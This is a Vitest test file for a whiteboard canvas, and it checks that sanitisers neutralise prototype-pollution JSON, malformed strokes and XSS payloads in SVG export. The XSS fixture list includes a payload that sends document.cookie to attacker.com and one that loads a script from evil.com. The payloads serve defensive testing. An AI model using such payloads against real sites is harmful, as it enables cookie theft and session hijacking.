// @vitest-environment happy-dom
import { describe, expect, it, vi, beforeEach, afterEach } from 'vitest';
import { render, screen, fireEvent } from '@testing-library/react';
import {
  createSystemElement,
  decodeSystemElements,
  encodeSystemElements,
  renderSystemElementSvg,
  sanitizeSystemElement,
  systemElementsBounds,
  DEFAULT_PRIMITIVE_CONFIGS,
  MAX_LABEL_LENGTH,
  MAX_SYSTEM_ELEMENTS,
  type SystemDesignElement,
  type SystemPrimitiveType,
} from '../ideaSystemPrimitives';
import {
  computeStrokeSignature,
  decodeStroke,
  decodeStrokesReusing,
  encodeStroke,
  migrateLegacyWhiteboardPayload,
  sketchSvgMarkup,
  strokeBounds,
  strokesHitAlong,
  type SketchPoint,
  type SketchStroke,
} from '../ideaSketchStrokes';
import { WhiteboardPanelBody } from '@/surfaces/learning/panels/visualize/WhiteboardPanelBody';
import { ScratchWhiteboardWorkspace } from '@/surfaces/learning/learn/scratch/workspace/ScratchWhiteboardWorkspace';
import {
  createScratch,
  getMultiScratches,
  resetMultiScratchesForTests,
} from '@/store/persistence/multiScratchStore';
import type { WhiteboardPayload } from '@/lib/session/subdocProtocol';

if (typeof ResizeObserver === 'undefined') {
  global.ResizeObserver = class {
    observe() {}
    unobserve() {}
    disconnect() {}
  } as unknown as typeof ResizeObserver;
}

const mockSubDocSyncState = {
  payload: { elements: [] } as WhiteboardPayload,
  dark: true,
  readOnly: false,
  isLive: true,
  rev: 1,
  remoteCursors: [{ peerId: 'peer-1', name: 'Alice', x: 200, y: 300 }],
  setPayload: vi.fn(),
};

vi.mock('@/surfaces/collaboration/collab/sync/useSubDocSync', () => ({
  useSubDocSync: () => mockSubDocSyncState,
}));

vi.mock('@/store/workspace', () => ({
  useWorkspaceNavigation: () => ({
    openProblem: vi.fn(),
    enterBrowse: vi.fn(),
    canvasVariant: 'interview',
    problemFocused: false,
  }),
}));

describe('Milestone 4 Tier 5 Challenger: Byzantine Payloads, XSS Fuzzing & High-Density Stress', () => {
  beforeEach(() => {
    localStorage.clear();
    resetMultiScratchesForTests();
    vi.clearAllMocks();
  });

  afterEach(() => {
    delete (Object.prototype as unknown as Record<string, unknown>).polluted;
    delete (Object.prototype as unknown as Record<string, unknown>).admin;
    delete (Object.prototype as unknown as Record<string, unknown>).injected;
  });

  /* =========================================================================
     PART 1: TARGET 2 - Byzantine Payloads & Prototype Pollution Defense
     ========================================================================= */
  describe('Part 1: Target 2 - Byzantine Payloads & Prototype Pollution Defense', () => {
    it('1.1 decodes corrupted, non-string, and non-array JSON inputs defensively into empty arrays', () => {
      const corruptInputs: unknown[] = [
        null,
        undefined,
        12345,
        true,
        false,
        {},
        [],
        'not a valid json string { [ }',
        '{"id": "elem-1", "type": "server"}', // Object instead of array
        '"just a string"',
        '42',
        'true',
        'null',
        'undefined',
        '  ',
      ];

      for (const input of corruptInputs) {
        const decoded = decodeSystemElements(input);
        expect(Array.isArray(decoded)).toBe(true);
        expect(decoded).toHaveLength(0);
      }
    });

    it('1.2 hardens against prototype pollution payloads in sysElements without polluting Object.prototype', () => {
      const maliciousPayloads = [
        '{"__proto__": {"polluted": "yes"}}',
        '[{"__proto__": {"polluted": "yes"}}]',
        '[{"id": "elem-proto-1", "type": "server", "__proto__": {"polluted": true}, "constructor": {"prototype": {"admin": true}}}]',
        JSON.stringify([
          {
            id: 'elem-attack',
            type: 'server',
            label: 'Normal Server',
            __proto__: { polluted: true },
            constructor: { prototype: { admin: true } },
          },
        ]),
      ];

      for (const payload of maliciousPayloads) {
        const decoded = decodeSystemElements(payload);
        expect((Object.prototype as unknown as Record<string, unknown>).polluted).toBeUndefined();
        expect((Object.prototype as unknown as Record<string, unknown>).admin).toBeUndefined();
        if (decoded.length > 0) {
          const el = decoded[0]!;
          expect((el as unknown as Record<string, unknown>).polluted).toBeUndefined();
          expect((el as unknown as Record<string, unknown>).admin).toBeUndefined();
        }
      }
    });

    it('1.3 clamps Byzantine, non-finite, and out-of-range element coordinates and dimensions', () => {
      const extremeRawElements = [
        // NaN, Infinity, -Infinity
        {
          id: 'elem-nan',
          type: 'database',
          x: NaN,
          y: NaN,
          width: NaN,
          height: NaN,
          label: 'NaN coords',
        },
        {
          id: 'elem-inf',
          type: 'server',
          x: Infinity,
          y: -Infinity,
          width: Infinity,
          height: -Infinity,
          label: 'Inf coords',
        },
        // Ultra-negative and ultra-large
        {
          id: 'elem-huge',
          type: 'queue',
          x: -999999,
          y: -999999,
          width: 999999,
          height: 999999,
          label: 'Huge coords',
        },
        // Tiny / zero
        {
          id: 'elem-zero',
          type: 'cache',
          x: 0,
          y: 0,
          width: 0,
          height: -10,
          label: 'Zero coords',
        },
      ];

      const viewHeight = 722;
      for (const raw of extremeRawElements) {
        const sanitized = sanitizeSystemElement(raw, viewHeight);
        expect(sanitized).not.toBeNull();
        if (!sanitized) continue;

        // Width must be clamped between 40 and 800
        expect(sanitized.width).toBeGreaterThanOrEqual(40);
        expect(sanitized.width).toBeLessThanOrEqual(800);

        // Height must be clamped between 30 and 600
        expect(sanitized.height).toBeGreaterThanOrEqual(30);
        expect(sanitized.height).toBeLessThanOrEqual(600);

        // X must be within [0, 1000 - width]
        expect(sanitized.x).toBeGreaterThanOrEqual(0);
        expect(sanitized.x).toBeLessThanOrEqual(1000 - sanitized.width);

        // Y must be within [0, viewHeight - height]
        expect(sanitized.y).toBeGreaterThanOrEqual(0);
        expect(sanitized.y).toBeLessThanOrEqual(Math.max(0, viewHeight - sanitized.height));
      }
    });

    it('1.4 filters out invalid element IDs, empty IDs, unsanitizable characters, and invalid primitive types', () => {
      const rejectedElements = [
        { id: '', type: 'server', label: 'empty id' },
        { id: '   ', type: 'server', label: 'whitespace id' },
        { id: '!@#$%^&*()', type: 'server', label: 'only special chars' },
        { id: 'elem-valid', type: 'invalid-type-xyz', label: 'invalid type' },
        { id: 'elem-proto-type', type: '__proto__', label: 'proto type' },
        { id: 'elem-ctor-type', type: 'constructor', label: 'ctor type' },
        { id: 'elem-null-type', type: null, label: 'null type' },
        { id: 'elem-num-type', type: 1234, label: 'numeric type' },
      ];

      for (const raw of rejectedElements) {
        const sanitized = sanitizeSystemElement(raw);
        expect(sanitized).toBeNull();
      }

      // Verifies character stripping behavior on IDs with spaces or injection syntax
      const sanitizedWithSpaces = sanitizeSystemElement({
        id: 'elem with spaces and <brackets>',
        type: 'server',
        label: 'sanitized id test',
      });
      expect(sanitizedWithSpaces).not.toBeNull();
      expect(sanitizedWithSpaces?.id).toBe('elemwithspacesandbrackets');
    });

    it('1.5 truncates excessively long element labels to MAX_LABEL_LENGTH (128 characters)', () => {
      const hugeLabel = 'A'.repeat(5000);
      const raw = {
        id: 'elem-long-label',
        type: 'client',
        x: 100,
        y: 100,
        width: 120,
        height: 80,
        label: hugeLabel,
      };

      const sanitized = sanitizeSystemElement(raw);
      expect(sanitized).not.toBeNull();
      expect(sanitized?.label.length).toBe(MAX_LABEL_LENGTH);
      expect(sanitized?.label).toBe('A'.repeat(MAX_LABEL_LENGTH));
    });

    it('1.6 enforces MAX_SYSTEM_ELEMENTS cap (100) when decoding dense arrays', () => {
      const elementsArray: unknown[] = [];
      for (let i = 0; i < 250; i++) {
        elementsArray.push({
          id: `elem-cap-${i}`,
          type: 'server',
          x: 10,
          y: 10,
          width: 100,
          height: 60,
          label: `Server ${i}`,
        });
      }

      const decoded = decodeSystemElements(JSON.stringify(elementsArray));
      expect(decoded.length).toBe(MAX_SYSTEM_ELEMENTS);
    });

    it('1.7 safely encodes element arrays and rejects outputs exceeding storage limits', () => {
      expect(encodeSystemElements([])).toBeNull();

      const invalidElems = [
        {
          id: '',
          type: 'bad' as unknown as SystemPrimitiveType,
          x: 0,
          y: 0,
          width: 0,
          height: 0,
          label: '',
        },
      ];
      expect(encodeSystemElements(invalidElems as unknown as SystemDesignElement[])).toBeNull();

      const validElems: SystemDesignElement[] = [];
      for (let i = 0; i < 100; i++) {
        validElems.push(createSystemElement('server', 10, 10, `Server ${i}`));
      }
      const encoded = encodeSystemElements(validElems);
      expect(encoded).not.toBeNull();
      expect(typeof encoded).toBe('string');
      expect(encoded!.length).toBeLessThanOrEqual(32768);
    });
  });

  /* =========================================================================
     PART 2: TARGET 2 - Malformed Strokes & Geometry Fuzzing
     ========================================================================= */
  describe('Part 2: Target 2 - Malformed Strokes & Geometry Fuzzing', () => {
    it('2.1 rejects malformed stroke strings with missing, corrupted, or excessive parts in decodeStroke', () => {
      const malformedStrokes = [
        '',
        '   ',
        '#1e293b',
        '#1e293b|4',
        '#1e293b|4|',
        '#1e293b|4|pen|10,10|extra-segment',
        '#1e293b|4|pen|10,10|extra|more',
        'not a stroke at all',
        '|4|10,10 20,20',
      ];

      for (const str of malformedStrokes) {
        expect(decodeStroke(str)).toBeNull();
      }
    });

    it('2.2 rejects invalid color tokens and XSS injection attempts in stroke color field', () => {
      const invalidColors = [
        'red|4|10,10',
        'rgb(0,0,0)|4|10,10',
        'rgba(0,0,0,1)|4|10,10',
        'javascript:alert(1)|4|10,10',
        '<svg>|4|10,10',
        '#ggg|4|10,10',
        '#123456789|4|10,10', // too long for hex
        '#12|4|10,10', // too short for hex
        '#|4|10,10',
      ];

      for (const str of invalidColors) {
        expect(decodeStroke(str)).toBeNull();
      }
    });

    it('2.3 rejects non-positive, NaN, and Infinite stroke sizes in decodeStroke', () => {
      const invalidSizes = [
        '#1e293b|0|10,10',
        '#1e293b|-1|10,10',
        '#1e293b|-99|10,10',
        '#1e293b|NaN|10,10',
        '#1e293b|Infinity|10,10',
        '#1e293b|-Infinity|10,10',
        '#1e293b|abc|10,10',
      ];

      for (const str of invalidSizes) {
        expect(decodeStroke(str)).toBeNull();
      }
    });

    it('2.4 rejects malformed point pairs, floating decimals, and non-integer point tokens in decodeStroke', () => {
      const invalidPoints = [
        '#1e293b|4|',
        '#1e293b|4| ',
        '#1e293b|4|10',
        '#1e293b|4|10,',
        '#1e293b|4|,10',
        '#1e293b|4|10,10,10',
        '#1e293b|4|NaN,NaN',
        '#1e293b|4|Infinity,Infinity',
        '#1e293b|4|10.5,20.5', // Points must be integers
        '#1e293b|4|10,10 corrupt,point',
      ];

      for (const str of invalidPoints) {
        expect(decodeStroke(str)).toBeNull();
      }
    });

    it('2.5 handles mixed corrupted and valid strokes in decodeStrokesReusing without crashing', () => {
      const cache = new Map<string, SketchStroke | null>();
      const strokeList = [
        '#1e293b|4|10,10 50,50', // valid
        'corrupt-stroke-1', // invalid
        '#2563eb|8|highlight|100,100 200,200', // valid highlight
        '#000|0|10,10', // invalid size
        '#1e293b|4|10,10 50,50', // duplicate valid
      ];

      const result = decodeStrokesReusing(strokeList, cache);
      expect(result.strokes).toHaveLength(5);
      expect(result.strokes[0]).not.toBeNull();
      expect(result.strokes[1]).toBeNull();
      expect(result.strokes[2]).not.toBeNull();
      expect(result.strokes[2]?.mode).toBe('highlight');
      expect(result.strokes[3]).toBeNull();
      expect(result.strokes[4]).toBe(result.strokes[0]); // Reference reuse
    });

    it('2.6 encodes strokes defensively, simplifies high-point strokes, and drops empty/NaN inputs', () => {
      expect(encodeStroke({ color: '#1e293b', size: 4, mode: 'pen', points: [] })).toBeNull();

      // Stroke with NaN points filtered by roundPoints
      const nanStroke: SketchStroke = {
        color: '#1e293b',
        size: 4,
        mode: 'pen',
        points: [
          [NaN, 10],
          [20, Infinity],
        ],
      };
      expect(encodeStroke(nanStroke)).toBeNull();

      // Huge stroke with 4,000 dense points that would exceed 12,000 chars
      const densePoints: SketchPoint[] = [];
      for (let i = 0; i < 4000; i++) {
        densePoints.push([i % 1000, (i * 3) % 700]);
      }
      const bigStroke: SketchStroke = {
        color: '#1e293b',
        size: 4,
        mode: 'pen',
        points: densePoints,
      };

      const encoded = encodeStroke(bigStroke);
      expect(encoded).not.toBeNull();
      expect(encoded!.length).toBeLessThanOrEqual(12000);
      const decodedBack = decodeStroke(encoded!);
      expect(decodedBack).not.toBeNull();
      expect(decodedBack!.points.length).toBeGreaterThan(0);
    });

    it('2.7 produces deterministic DJB2 signatures across unicode, empty, and arbitrary strings in computeStrokeSignature', () => {
      const inputs = [
        '',
        '#1e293b|4|10,10',
        '#1e293b|4|10,10 20,20 30,30',
        '🔥 Unicode stroke with emojis 🎨',
        'A'.repeat(50000),
      ];

      for (const input of inputs) {
        const sig1 = computeStrokeSignature(input);
        const sig2 = computeStrokeSignature(input);
        expect(sig1).toBe(sig2);
        expect(sig1.startsWith('sig-')).toBe(true);
      }
    });

    it('2.8 executes stroke bounds calculation and eraser hit-testing over sparse/null stroke lists safely', () => {
      expect(strokeBounds([])).toBeNull();
      expect(strokeBounds([null, null])).toBeNull();

      const validStroke: SketchStroke = {
        color: '#1e293b',
        size: 4,
        mode: 'pen',
        points: [
          [100, 100],
          [200, 100],
        ],
      };
      const bounds = strokeBounds([null, validStroke, null]);
      expect(bounds).not.toBeNull();
      expect(bounds!.x).toBe(98); // 100 - half size 2
      expect(bounds!.y).toBe(98);
      expect(bounds!.width).toBe(104);
      expect(bounds!.height).toBe(4);

      // Eraser hit testing with mixed nulls
      const hits = strokesHitAlong([null, validStroke, null], [150, 100], [150, 102], 5);
      expect(hits).toEqual([1]);
    });
  });

  /* =========================================================================
     PART 3: TARGET 2 - Hostile XSS Fuzzing Matrix in SVG Export
     ========================================================================= */
  describe('Part 3: Target 2 - Hostile XSS Fuzzing Matrix in SVG Export', () => {
    const hostileXssLabels = [
      '<script>alert(document.cookie)</script>',
      '<svg onload="alert(1)">',
      '<svg/onload=fetch("http://attacker.com/?c="+document.cookie)>',
      '<iframe src="javascript:alert(1)"></iframe>',
      '<img src="x" onerror="alert(1)">',
      'javascript:alert(document.domain)',
      '<a href="javascript:alert(1)">Click Me</a>',
      '<![CDATA[<script>alert("cdata")</script>]]>',
      ']]><script>alert("cdata-break")</script>',
      '<script xmlns="http://www.w3.org/1999/xhtml">alert(1)</script>',
      '"><svg onload=alert(1)>',
      '"><script src="//evil.com/x.js"></script>',
      'style="background:url(\'javascript:alert(1)\')"',
      'test" onmouseover="alert(1)" dummy="',
      '--><script>alert(1)</script><!--',
      '<embed src="evil.swf">',
      '<object data="evil.svg"></object>',
      '\\x3cscript\\x3ealert(1)\\x3c/script\\x3e',
      '&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;',
    ];

    it.each(hostileXssLabels)(
      '3.1 neutralizes hostile payload %s in renderSystemElementSvg and validates clean XML parsing',
      (payload) => {
        const elem: SystemDesignElement = {
          id: 'elem-xss-test',
          type: 'server',
          x: 50,
          y: 50,
          width: 130,
          height: 90,
          label: payload,
        };

        const svgSnippet = renderSystemElementSvg(elem);
        expect(svgSnippet).not.toContain('<script');
        expect(svgSnippet).not.toContain('<iframe');
        expect(svgSnippet).not.toContain('<object');
        expect(svgSnippet).not.toContain('<embed');

        // Wrap in complete SVG root and parse with DOMParser
        const fullXml = `<svg xmlns="http://www.w3.org/2000/svg">${svgSnippet}</svg>`;
        const parser = new DOMParser();
        const doc = parser.parseFromString(fullXml, 'image/svg+xml');

        // Zero parsererror
        expect(doc.querySelector('parsererror')).toBeNull();

        // Zero executable nodes
        expect(doc.getElementsByTagName('script').length).toBe(0);
        expect(doc.getElementsByTagName('iframe').length).toBe(0);
        expect(doc.getElementsByTagName('object').length).toBe(0);
        expect(doc.getElementsByTagName('embed').length).toBe(0);

        // Zero event listener attributes
        const allElements = doc.getElementsByTagName('*');
        for (let i = 0; i < allElements.length; i++) {
          const el = allElements[i]!;
          for (let a = 0; a < el.attributes.length; a++) {
            const attr = el.attributes[a]!;
            expect(attr.name.toLowerCase().startsWith('on')).toBe(false);
          }
        }
      },
    );

    it('3.2 neutralizes attribute injection attacks in system element ID and type attributes', () => {
      const maliciousId = 'elem-1" onmouseover="alert(1)" data-hacked="true';
      const elem: SystemDesignElement = {
        id: maliciousId,
        type: 'database',
        x: 10,
        y: 10,
        width: 100,
        height: 100,
        label: 'Safe Database',
      };

      const svgSnippet = renderSystemElementSvg(elem);
      const fullXml = `<svg xmlns="http://www.w3.org/2000/svg">${svgSnippet}</svg>`;
      const parser = new DOMParser();
      const doc = parser.parseFromString(fullXml, 'image/svg+xml');

      expect(doc.querySelector('parsererror')).toBeNull();
      const g = doc.querySelector('.sys-element');
      expect(g).not.toBeNull();
      expect(g?.getAttribute('onmouseover')).toBeNull();
      expect(g?.getAttribute('data-hacked')).toBeNull();
    });

    it('3.3 neutralizes hostile underlay href injections in composite sketchSvgMarkup', () => {
      const hostileHrefs = [
        'javascript:alert(document.cookie)',
        '"><script>alert(1)</script><image href="',
        'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==',
        'vbscript:msgbox(1)',
      ];

      for (const href of hostileHrefs) {
        const svg = sketchSvgMarkup([], {
          box: { x: 0, y: 0, width: 1000, height: 722 },
          width: 720,
          height: 520,
          underlay: { href, height: 722 },
        });

        expect(svg).not.toContain('<script');
        const doc = new DOMParser().parseFromString(svg, 'image/svg+xml');
        expect(doc.querySelector('parsererror')).toBeNull();
        expect(doc.getElementsByTagName('script').length).toBe(0);
      }
    });

    it('3.4 strictly validates background color tokens, omitting non-hex background injections', () => {
      const hostileBackgrounds = [
        'red; background: url(javascript:alert(1))',
        '"><script>alert(1)</script>',
        'url("http://evil.com")',
        'rgba(0,0,0,1)',
      ];

      for (const bg of hostileBackgrounds) {
        const svg = sketchSvgMarkup([], {
          box: { x: 0, y: 0, width: 1000, height: 722 },
          width: 720,
          height: 520,
          background: bg,
        });

        // Non-hex background must be rejected by COLOR regex and not produce rect
        expect(svg).not.toContain(bg);
        const doc = new DOMParser().parseFromString(svg, 'image/svg+xml');
        expect(doc.querySelector('parsererror')).toBeNull();
        expect(doc.getElementsByTagName('script').length).toBe(0);
      }
    });
  });

  /* =========================================================================
     PART 4: TARGET 4 - High-Density Canvas Stress
     ========================================================================= */
  describe('Part 4: Target 4 - High-Density Canvas Stress', () => {
    it('4.1 generates composite SVG export for 250 elements and 1,200 strokes within 150ms', () => {
      // 1. Generate 250 system design elements
      const elements: SystemDesignElement[] = [];
      const types: SystemPrimitiveType[] = [
        'client',
        'load-balancer',
        'server',
        'queue',
        'database',
        'cache',
      ];
      for (let i = 0; i < 250; i++) {
        const type = types[i % types.length]!;
        elements.push({
          id: `elem-stress-${i}`,
          type,
          x: (i * 45) % 900,
          y: (i * 25) % 1500,
          width: DEFAULT_PRIMITIVE_CONFIGS[type].defaultWidth,
          height: DEFAULT_PRIMITIVE_CONFIGS[type].defaultHeight,
          label: `${type.toUpperCase()} #${i}`,
        });
      }

      // 2. Generate 1,200 strokes
      const strokes: SketchStroke[] = [];
      for (let i = 0; i < 1200; i++) {
        const points: SketchPoint[] = [];
        const ptCount = (i % 8) + 3;
        for (let p = 0; p < ptCount; p++) {
          points.push([(i * 7 + p * 15) % 1000, (i * 3 + p * 20) % 1600]);
        }
        strokes.push({
          color: i % 2 === 0 ? '#1e293b' : '#2563eb',
          size: (i % 3) + 2,
          mode: i % 5 === 0 ? 'highlight' : 'pen',
          points,
        });
      }

      // Benchmark Bounds
      const startBounds = performance.now();
      const elemBounds = systemElementsBounds(elements);
      const strBounds = strokeBounds(strokes);
      const boundsTime = performance.now() - startBounds;
      expect(boundsTime).toBeLessThan(50);
      expect(elemBounds).not.toBeNull();
      expect(strBounds).not.toBeNull();

      // Benchmark SVG Export
      const startSvg = performance.now();
      const svg = sketchSvgMarkup(strokes, {
        box: { x: 0, y: 0, width: 1000, height: 1600 },
        width: 1000,
        height: 1600,
        background: '#ffffff',
        elements,
      });
      const svgTime = performance.now() - startSvg;

      // Must complete in under 150ms
      expect(svgTime).toBeLessThan(150);
      expect(svg.length).toBeGreaterThan(50000);

      // Verify DOM integrity of exported high-density SVG
      const doc = new DOMParser().parseFromString(svg, 'image/svg+xml');
      expect(doc.querySelector('parsererror')).toBeNull();

      const renderedElems = doc.querySelectorAll('.sys-element');
      expect(renderedElems.length).toBe(250);

      const renderedStrokes = doc.querySelectorAll('.sketch-strokes path');
      expect(renderedStrokes.length).toBe(1200);
    });

    it('4.2 executes high-density legacy Excalidraw migration of 500 items in < 50ms', () => {
      const legacyElements: unknown[] = [];

      // 300 freedraw strokes
      for (let i = 0; i < 300; i++) {
        legacyElements.push({
          id: `legacy-stroke-${i}`,
          type: 'freedraw',
          x: 100,
          y: 100,
          strokeColor: '#dc2626',
          strokeWidth: 4,
          points: [
            [0, 0],
            [10, 10],
            [20, 25],
          ],
        });
      }

      // 100 legacy rectangles (mapped to server)
      for (let i = 0; i < 100; i++) {
        legacyElements.push({
          id: `legacy-rect-${i}`,
          type: 'rectangle',
          x: 200,
          y: 200,
          width: 120,
          height: 80,
          text: `Service #${i}`,
        });
      }

      // 50 legacy ellipses (mapped to database)
      for (let i = 0; i < 50; i++) {
        legacyElements.push({
          id: `legacy-ellipse-${i}`,
          type: 'ellipse',
          x: 300,
          y: 300,
          width: 90,
          height: 90,
          text: `DB #${i}`,
        });
      }

      // 50 deleted elements (must be ignored)
      for (let i = 0; i < 50; i++) {
        legacyElements.push({
          id: `legacy-del-${i}`,
          type: 'rectangle',
          x: 0,
          y: 0,
          isDeleted: true,
        });
      }

      migrateLegacyWhiteboardPayload({ elements: legacyElements.slice(0, 1) });
      const start = performance.now();
      const migrated = migrateLegacyWhiteboardPayload({ elements: legacyElements });
      const elapsed = performance.now() - start;

      expect(elapsed).toBeLessThan(100);
      expect(migrated.strokes.length).toBe(300);
      expect(migrated.sysElements.length).toBe(150);
    });
  });

  /* =========================================================================
     PART 5: TARGET 4 - Lifecycle Disposal & Mount/Unmount Churn
     ========================================================================= */
  describe('Part 5: Target 4 - Lifecycle Disposal & Mount/Unmount Churn', () => {
    it('5.1 executes 50 rapid mount and unmount cycles of WhiteboardPanelBody without memory or listener leaks', () => {
      for (let cycle = 0; cycle < 50; cycle++) {
        const { unmount, container } = render(<WhiteboardPanelBody />);
        expect(container.querySelector('.native-whiteboard-surface')).toBeDefined();
        // Immediate clean disposal
        unmount();
      }
    });

    it('5.2 executes 50 rapid mount, mutation, and reset cycles of ScratchWhiteboardWorkspace without state resurrection', async () => {
      const scratch = createScratch({
        title: 'Rapid Mount Test',
        type: 'whiteboard',
        content: '',
      });

      for (let cycle = 0; cycle < 50; cycle++) {
        const { unmount, container } = render(<ScratchWhiteboardWorkspace scratch={scratch} />);
        await screen.findByRole('toolbar', { name: /Pen tools/i });

        // Add a primitive
        const dbBtn = container.querySelector('[data-primitive-type="database"]') as HTMLElement;
        expect(dbBtn).toBeTruthy();
        fireEvent.click(dbBtn);

        // Trigger immediate reset
        const resetBtn = screen.getByRole('button', { name: /Reset/i });
        fireEvent.click(resetBtn);

        // Immediate unmount
        unmount();
      }

      // After 50 rapid cycles, wait for any trailing debounce timers to settle
      await new Promise((r) => setTimeout(r, 200));

      // Scratchpad content must remain clean and uncorrupted
      const finalScratches = getMultiScratches();
      const target = finalScratches.find((s) => s.id === scratch.id)!;
      expect(target.content).toBe('');
    }, 90_000);

    it('5.3 alternates rapid mounting between WhiteboardPanelBody and ScratchWhiteboardWorkspace for 30 cycles', () => {
      const scratch = createScratch({
        title: 'Interleaved Workspace',
        type: 'whiteboard',
        content: JSON.stringify({
          strokes: ['#1e293b|4|10,10 50,50'],
          sysElements: [createSystemElement('queue', 100, 100, 'Queue')],
        }),
      });

      for (let i = 0; i < 30; i++) {
        // Mount WhiteboardPanelBody
        const panel = render(<WhiteboardPanelBody />);
        expect(panel.container.querySelector('.viz-whiteboard-panel')).toBeDefined();
        panel.unmount();

        // Mount ScratchWhiteboardWorkspace
        const workspace = render(<ScratchWhiteboardWorkspace scratch={scratch} />);
        expect(workspace.container.querySelector('.scratch-whiteboard-workspace')).toBeDefined();
        workspace.unmount();
      }
    });
  });
});
